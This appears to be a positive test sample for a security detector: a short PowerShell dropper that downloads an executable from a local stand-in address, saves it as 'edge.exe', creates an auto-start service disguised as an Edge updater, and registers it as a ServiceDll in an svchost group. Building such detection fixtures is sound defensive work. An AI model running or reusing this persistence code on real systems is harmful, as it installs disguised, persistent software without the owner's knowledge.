# Positive: a PowerShell dropper registers a miner image as a ServiceDll
# service under an svchost group. It must keep triaging as suspicious
# svchost persistence after the near-miss tightening.
$ErrorActionPreference = 'SilentlyContinue'
$edge = "$env:TEMP\edge.exe"
(New-Object Net.WebClient).DownloadFile('http://127.0.0.1:8080/e', $edge)
$name = 'EdgeUpd'
& sc.exe create $name binPath= "`"$edge`"" start= auto | Out-Null
$keyPath = "HKLM:\SYSTEM\CurrentControlSet\Services\$name\Parameters"
New-ItemProperty -Path $keyPath -Name ServiceDll -PropertyType ExpandString -Value $edge -Force | Out-Null
$groupKey = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\svchost\LocalServiceAndNetworkRestricted'
New-ItemProperty -Path $groupKey -Name $name -PropertyType String -Value 'EdgeUpd' -Force | Out-Null
